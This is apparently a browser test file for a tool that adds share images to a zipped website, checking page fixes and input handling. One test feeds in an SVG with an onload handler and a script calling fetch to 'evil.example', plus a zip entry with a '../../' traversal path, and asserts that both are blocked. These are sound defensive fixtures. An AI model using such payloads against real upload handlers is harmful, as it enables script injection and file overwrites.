import { strToU8, unzipSync, zipSync } from 'fflate';
import { expect, it } from 'vitest';
import { addLogo, file, menu, page, save, studio } from './setup.js';

studio(() => {
  it('fixes a zipped site and leaves everything else alone', async () => {
    await addLogo();
    await page.getByLabel('Web address').fill('https://green.example');
    const head = (extra: string) => `<!doctype html>\n<html><head><title>Hi</title>${extra}</head><body><script>window.ran = 1</script><p>Text</p></body></html>\n`;
    const latin = Uint8Array.from([...strToU8('<!doctype html><title>Caf'), 0xe9, ...strToU8('</title>')]);
    const site = { 'dist/index.html': strToU8(head('')), 'dist/a/index.html': strToU8(head('<meta property="og:image" content="/mine.jpg">')), 'dist/old.html': latin, 'dist/favicon.ico': strToU8('mine'), 'dist/app.js': strToU8('let a = 1') };
    await page.getByRole('button', { name: 'Check and fix' }).click();
    await page.getByLabel('Add HTML files or a zip of your site').setInputFiles(file('site.zip', zipSync(site)));
    await page.getByText('3 pages and 2 other files.').waitFor();
    await page.getByText('2 pages will change.').waitFor();
    await page.getByText('What happens to each page').click();
    await page.getByText('Because it is not saved as UTF-8').waitFor();
    const kept = unzipSync(await save('Download the fixed site'));
    expect(Buffer.from(kept['index.html']!).toString()).toContain('https://green.example/og/index.png');
    expect(Buffer.from(kept['a/index.html']!).toString()).not.toContain('og:image:width');
    expect(Buffer.from(kept['old.html']!)).toEqual(Buffer.from(latin));
    expect(Buffer.from(kept['favicon.ico']!).toString()).toBe('mine');
    expect(Buffer.from(kept['app.js']!).toString()).toBe('let a = 1');
    expect(kept['og/a.png']).toBeDefined();
    await page.getByText('Replace it with mine').click();
    await page.getByLabel(/Overwrite 1 file /).check();
    const replaced = unzipSync(await save('Download the fixed site'));
    expect(Buffer.from(replaced['a/index.html']!).toString()).not.toContain('mine.jpg');
    expect(replaced['favicon.ico']!.length).toBeGreaterThan(100);
    expect(await page.evaluate('window.ran')).toBeUndefined();
  });

  it('explains bad input and survives it', async () => {
    await page.getByLabel('Add your logo').setInputFiles(file('mark.svg', '<svg viewBox="0 0 1 1"><g></svg>'));
    await page.getByText('Needs fixing:').waitFor();
    await page.getByLabel('Change logo').setInputFiles(file('evil.svg', '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10" onload="parent.ran=1"><script>parent.ran = 1; fetch("https://evil.example")</script><circle cx="5" cy="5" r="4"/></svg>'));
    await page.getByAltText('Share image for Home').waitFor();
    expect(await page.evaluate('window.ran')).toBeUndefined();
    await page.getByLabel('Web address').fill('nope');
    await page.getByText('Web address: must be an http(s) URL').waitFor();
    expect(await page.getByRole('button', { name: 'Download everything' }).isDisabled()).toBe(true);
    await page.getByLabel('Web address').fill('https://ok.example');
    await page.getByText('Web address: must be an http(s) URL').waitFor({ state: 'detached' });
    await menu();
    const importer = page.getByLabel('Import project');
    await importer.setInputFiles(file('x.zip', 'not a zip'));
    await page.getByText('This zip file cannot be read.').waitFor();
    await importer.setInputFiles(file('x.zip', zipSync({ '../../evil.txt': strToU8('x') })));
    await page.getByText('The zip has an unsafe path').waitFor();
    await importer.setInputFiles(file('x.zip', zipSync({ 'a.txt': strToU8('x') })));
    await page.getByText('This zip has no mocha-og.config.json').waitFor();
    await page.getByAltText('Share image for Home').waitFor();
  });
});
